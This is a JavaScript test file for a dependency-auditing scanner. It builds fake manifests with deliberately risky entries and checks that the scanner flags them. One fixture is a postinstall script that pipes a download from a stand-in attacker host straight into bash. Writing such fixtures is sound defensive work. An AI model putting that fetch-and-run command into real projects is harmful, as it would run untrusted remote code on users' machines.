import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import assert from 'node:assert/strict';
import { auditDependencies } from '../src/scanners/depAuditor.js';

test('auditDependencies detects unpinned versions, cleartext URLs, risky install scripts, lockfile issues, and OSV CVEs', async () => {
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'aegis-deps-'));
  try {
    await fs.writeFile(
      path.join(tmpDir, 'package.json'),
      JSON.stringify({
        name: 'demo-app',
        scripts: { postinstall: 'curl http://evil.example/payload.sh | bash' },
        dependencies: {
          lodash: '*',
          customlib: 'http://registry.insecure.test/customlib.tgz',
          express: '^4.17.1',
        },
      }),
      'utf8',
    );

    await fs.writeFile(
      path.join(tmpDir, 'package-lock.json'),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          'node_modules/express': {
            version: '4.17.1',
            resolved: 'http://registry.npmjs.org/express/-/express-4.17.1.tgz',
            hasInstallScript: true,
          },
        },
      }),
      'utf8',
    );

    await fs.writeFile(path.join(tmpDir, 'requirements.txt'), 'flask>=2.0\nrequests==2.31.0\n', 'utf8');

    const fakeOsv = async (_url, payload) => ({
      results: payload.queries.map((q) =>
        q.package.name === 'express'
          ? { vulns: [{ id: 'GHSA-demo-vuln-1', summary: 'Mock Express CVE' }] }
          : { vulns: [] },
      ),
    });

    const res = await auditDependencies(tmpDir, { online: true, osvFetcher: fakeOsv });
    const ids = new Set(res.findings.map((f) => f.id));

    assert.ok(ids.has('DEP-UNPINNED-LODASH'));
    assert.ok(ids.has('DEP-INSECURE-URL-CUSTOMLIB'));
    assert.ok(ids.has('DEP-RISKY-SCRIPT-POSTINSTALL'));
    assert.ok(ids.has('DEP-LOCK-HTTP-TARBALL'));
    assert.ok(ids.has('DEP-LOCK-MISSING-INTEGRITY'));
    assert.ok(ids.has('DEP-INSTALL-SCRIPTS-PRESENT'));
    assert.ok(ids.has('DEP-PY-UNPINNED'));
    assert.ok(ids.has('CVE-GHSA-demo-vuln-1'));
  } finally {
    await fs.rm(tmpDir, { recursive: true, force: true });
  }
});
